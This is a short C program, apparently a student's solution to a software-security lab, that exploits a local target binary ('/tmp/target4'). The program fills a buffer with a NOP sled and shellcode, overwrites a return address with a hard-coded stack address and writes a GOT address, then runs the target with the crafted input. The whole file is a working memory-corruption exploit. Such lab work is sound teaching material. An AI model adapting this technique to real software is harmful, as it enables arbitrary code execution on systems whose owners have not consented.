#include <string.h>
#include <unistd.h>
#include "shellcode.h"
#include "write_xploit.h"

#define TARGET "/tmp/target4"
#define DEFAULT_FILE "/tmp/xploit4_output"

int main(void)
{
  // TODO determine size of exploit
  char exploit[129];

  // TODO fill exploit buffer
  memset(exploit, 0x90, 129);
  memcpy(exploit + 20, shellcode, 24);
  unsigned long long ret = 0x7ffffffeec70 + 10;
  memcpy(exploit + 64, &ret, 8);
  unsigned long long got = 0x555555558018;
  memcpy(exploit + 72, &got, 8);

  write_xploit(exploit, sizeof(exploit), DEFAULT_FILE);

  char *args[] = { TARGET, DEFAULT_FILE, NULL };
  char *env[] = { NULL };

  execve(TARGET, args, env);
  perror("execve failed");
  fprintf(stderr, "try running \"sudo make install\" in the targets directory\n");

  return 0;
}